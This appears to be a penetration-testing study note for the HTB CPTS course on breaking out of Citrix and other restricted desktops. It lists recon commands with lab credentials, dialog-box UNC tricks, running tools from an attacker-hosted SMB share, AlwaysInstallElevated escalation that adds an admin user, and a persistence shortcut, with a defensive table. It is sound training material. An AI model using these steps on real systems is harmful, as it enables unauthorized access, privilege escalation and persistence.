---
tags:
  - cpts
  - penetration-testing
  - citrix-breakout

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Citrix Breakout

> **🎯 Objective:** Understand how to escape restricted virtualization environments like Citrix, Terminal Services, and AWS AppStream.

---

## 📋 Overview

Citrix breakout involves escaping from highly restrictive virtualized environments such as Terminal Services, Citrix, AWS AppStream, CyberArk PSM, and Kiosk environments. These platforms implement lock-down measures to minimize security impact, but breakout techniques can bypass these restrictions to gain command execution and privilege escalation.

**Key Concepts:**
- Dialog Box Methodology
- UNC Path Technique
- SMB Share Access
- Alternate File System Tools
- Registry Editor Bypass
- Shortcut Hijacking
- Script Execution Bypass
- Privilege Escalation Techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p 3389,2512 <target_ip> -oN nmap_initial.txt
```

### Service-Specific Enumeration
```bash
crackmapexec smb <target_ip> -u htb-student -p HTB_@cademy_stdnt! --shares > smb_shares.txt
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Restricted file system access via File Explorer | Limited command execution capabilities | Medium |
| Blocked UNC path access in dialog boxes | Inability to bypass restrictions | High |
| Lack of alternative file managers and registry editors | Difficulty in accessing restricted directories and modifying the registry | High |
| Disabled AlwaysInstallElevated policy | No easy privilege escalation vectors | High |

### Misconfiguration Checklist
- [ ] Restricted file system access via File Explorer
- [ ] Blocked UNC path access in dialog boxes
- [ ] Lack of alternative file managers and registry editors
- [ ] Disabled AlwaysInstallElevated policy

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Dialog Box Methodology
```bash
# Steps:
1. Run Paint from Start Menu
2. Click File > Open to open Dialog Box
3. Enter UNC path: \\127.0.0.1\c$\users\pmorgan
4. Set File-Type to "All Files"
5. Press Enter to gain directory access

# Result: Bypasses File Explorer restrictions
```

### Attack Vector 2: SMB Share Access from Restricted Environment
```bash
# On attacking machine (Ubuntu/Kali):
smbserver.py -smb2support share $(pwd)

# Steps:
1. Open Paint > File > Open
2. Enter UNC path: \\<attacker_ip>\share
3. Set File-Type to "All Files"
4. Browse and execute files directly from share

# Example custom binary execution:
- Right-click on executable
- Select "Open" to run directly
```

### Attack Vector 3: Privilege Escalation via AlwaysInstallElevated
```powershell
Import-Module .\PowerUp.ps1
Write-UserAddMSI
# Execute UserAdd.msi to create new admin user
runas /user:newadmin cmd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
.\winPEAS.exe
whoami /all
whoami /priv
```

### Persistence & Lateral Movement
```cmd
# Create new shortcut for persistence:
$WshShell = New-Object -comObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut("C:\Users\<user>\Desktop\pwn.lnk")
$Shortcut.TargetPath = "C:\Windows\System32\cmd.exe"
$Shortcut.Save()
```

---

## 🗺️ Exam Mental Model

```text
Citrix Breakout -> Dialog Box Methodology -> UNC Path Technique -> SMB Share Access -> Alternative File Managers -> Registry Editor Bypass -> Shortcut Hijacking -> Script Execution Bypass -> Privilege Escalation Techniques
```

> [!SUCCESS] Citrix Breakout Rule of Thumb
> Always look for dialog boxes and alternative file managers to bypass restrictions.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Dialog box UNC path access | Monitor unusual dialog box usage patterns | Block UNC path access in dialog boxes |
| Alternative file manager execution | Monitor process spawning of Explorer++ and Q-Dir | Implement application allowlisting |
| Registry editor process spawning | Monitor registry editor processes | Restrict registry access via group policies |
| MSI installation outside normal channels | Monitor for unexpected MSI installations | Disable AlwaysInstallElevated policy |
| UAC bypass script execution | Monitor for Bypass-UAC.ps1 and similar scripts | Enhanced UAC configuration |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Dialog boxes provide powerful mechanisms to bypass file system restrictions.
> 2. UNC paths can be used to access restricted directories via dialog boxes.
> 3. Alternative tools like Explorer++ and registry editors can bypass group policy restrictions.
> 4. SMB shares enable tool transfer and execution in restricted environments.
> 5. AlwaysInstallElevated policy exploitation provides reliable privilege escalation vectors.
> 6. UAC bypass is often necessary even with admin users.
> 7. Script execution (.bat, .vbs, .ps1) can provide multiple breakout vectors.

---

## 🔗 Related Topics

- [[Terminal Services Breakout]]
- [[AWS AppStream Escalation]]
- [[Kiosk Environment Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Citrix Breakout
- [ ] CTF Challenge: SMB Share Access
- [ ] Reproduce exploit manually without tools